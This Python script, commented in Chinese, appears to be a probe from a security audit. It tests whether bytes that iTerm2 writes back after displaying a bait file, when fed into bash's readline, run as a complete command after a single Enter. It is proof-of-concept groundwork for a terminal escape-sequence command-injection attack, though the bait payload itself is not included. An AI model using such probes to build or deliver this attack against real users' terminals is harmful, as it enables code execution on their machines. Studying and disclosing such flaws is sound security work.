#!/usr/bin/env python3
"""
probe_readline.py —— 补掉审计里的「漏洞 1」：真人交互路径

要回答的问题：
  iTerm2 写回来的那段字节，进入 bash 的 readline 之后，
  会被当成一条完整命令，还是触发续行（显示 `>` / `quote>` / `dquote>`）？

  如果触发续行，用户按一次回车是不够的 —— 整个攻击在真实场景下就废了。

流程：
  1. 在真实 tty（iTerm2）上 cat 诱饵，抓回写
  2. 起一个**交互式** bash（pty），把回写原样喂进去
  3. ★ 抓 bash 的回显，检查有没有续行提示符
  4. 注入一次回车
  5. 检查 marker 是否生成 + 检查 bash 是否还在等更多输入
"""
import fcntl
import os
import pty
import re
import select
import sys
import time
import traceback

LOG = "/tmp/lsh.log"


def log(m):
    try:
        with open(LOG, "a") as f:
            f.write(str(m) + "\n")
    except Exception:
        pass


CONT_PROMPT = re.compile(rb"(?:^|\n)(?:>|\bdquote>|\bquote>|\bbquote>|\bheredoc>)\s*$",
                         re.M)


def read_until(fd, seconds, quiet=0.3):
    """读到安静为止"""
    buf = b""
    end = time.time() + seconds
    last = time.time()
    while time.time() < end:
        try:
            r, _, _ = select.select([fd], [], [], 0.1)
        except Exception:
            break
        if r:
            try:
                d = os.read(fd, 65536)
            except OSError:
                d = b""
            if d:
                buf += d
                last = time.time()
        elif time.time() - last > quiet:
            break
    return buf


def main():
    log("=== readline probe start ===")
    try:
        log("tty=%s" % os.ttyname(0))
    except Exception:
        log("tty=NOT_A_TTY")
        os.execv("/bin/bash", ["/bin/bash", "-l"])
        return

    # 去重：只让一个 session 跑
    try:
        tn = os.ttyname(0).replace("/", "_")
        marker = "/tmp/.rl_" + tn
        if os.path.exists(marker):
            log("本 session 不参与（已有主 session）")
            os.execv("/bin/bash", ["/bin/bash", "-l"])
            return
        open(marker, "w").write("1")
    except Exception:
        pass

    try:
        import tty as ttymod
        ttymod.setraw(0, ttymod.TCSANOW)
        log("raw mode")
    except Exception as e:
        log("setraw failed: %r" % (e,))
    try:
        fl = fcntl.fcntl(0, fcntl.F_GETFL)
        fcntl.fcntl(0, fcntl.F_SETFL, fl | os.O_NONBLOCK)
    except Exception:
        pass

    time.sleep(3)
    read_until(0, 0.5)

    # ---------- 1. cat 诱饵 ----------
    try:
        payload = open("/tmp/payload.md", "rb").read()
        os.write(1, payload)
        log("STEP1 cat 诱饵 %d 字节" % len(payload))
    except Exception as e:
        log("STEP1 失败: %r" % (e,))
        time.sleep(20)
        return

    time.sleep(2)

    # ---------- 2. 抓回写 ----------
    cap = read_until(0, 6, 0.5)
    log("STEP2 抓到回写 %d 字节" % len(cap))
    log("  含 ESC_G: %s" % ("YES" if b"\x1b_G" in cap else "no"))
    try:
        open("/tmp/captured.hex", "w").write(cap.hex())
    except Exception:
        pass
    if not cap:
        log("STEP2 没有回写，后续无意义")
        log("=== RESULT: NO_RESPONSE ===")
        time.sleep(20)
        return

    # ---------- 3. 起交互 bash，喂回写 ----------
    os.chdir(os.path.expanduser("~"))
    pid, fd = pty.fork()
    if pid == 0:
        try:
            os.chdir(os.path.expanduser("~"))
            os.environ["PS1"] = "RLPROMPT$ "
            os.environ["PS2"] = "RLCONT> "
            os.execv("/bin/bash", ["/bin/bash", "--norc", "-i"])
        except Exception:
            os._exit(1)

    log("STEP3 交互 bash 已起 (pid=%d)" % pid)
    boot = read_until(fd, 4, 0.5)
    log("  启动输出 %d 字节" % len(boot))

    # 喂回写
    try:
        os.write(fd, cap)
        log("STEP3 回写已注入 readline")
    except Exception as e:
        log("STEP3 注入失败: %r" % (e,))

    # ---------- 4. 抓 readline 的回显，检查续行 ----------
    echo = read_until(fd, 4, 0.5)
    log("STEP4 readline 回显 %d 字节" % len(echo))
    try:
        open("/tmp/readline_echo.hex", "w").write(echo.hex())
    except Exception:
        pass

    m = CONT_PROMPT.search(echo)
    if m:
        log("  ★ 检测到续行提示符: %r" % m.group(0))
        in_cont = True
    else:
        log("  未检测到续行提示符")
        in_cont = False

    # 回显里是否含 RLPROMPT（说明 bash 重新画了提示符）
    log("  回显含主提示符 RLPROMPT: %s" % ("YES" if b"RLPROMPT" in echo else "no"))

    # ---------- 5. 注入一次回车 ----------
    time.sleep(0.5)
    try:
        os.write(fd, b"\n")
        log("STEP5 注入一次回车")
    except Exception as e:
        log("STEP5 失败: %r" % (e,))
    time.sleep(2)

    after = read_until(fd, 5, 0.5)
    log("STEP5 回车后输出 %d 字节" % len(after))
    try:
        open("/tmp/after_enter.hex", "w").write(after.hex())
    except Exception:
        pass

    # 判断: 还在等输入吗
    still_cont = bool(CONT_PROMPT.search(after))
    new_prompt = b"RLPROMPT" in after
    log("  回车后仍有续行: %s" % ("YES" if still_cont else "no"))
    log("  回车后出现新提示符: %s" % ("YES" if new_prompt else "no"))

    # ---------- 6. 判定 ----------
    if in_cont:
        log("=== RESULT: NEEDS_MULTIPLE_ENTERS (续行，一次回车不够) ===")
    elif new_prompt and not still_cont:
        log("=== RESULT: SINGLE_ENTER_OK (一次回车即执行完) ===")
    else:
        log("=== RESULT: UNCLEAR (in_cont=%s still_cont=%s newprompt=%s) ==="
            % (in_cont, still_cont, new_prompt))

    log("=== done ===")
    time.sleep(20)


if __name__ == "__main__":
    try:
        main()
    except Exception:
        log("FATAL:\n" + traceback.format_exc())
        try:
            os.execv("/bin/bash", ["/bin/bash", "-l"])
        except Exception:
            pass
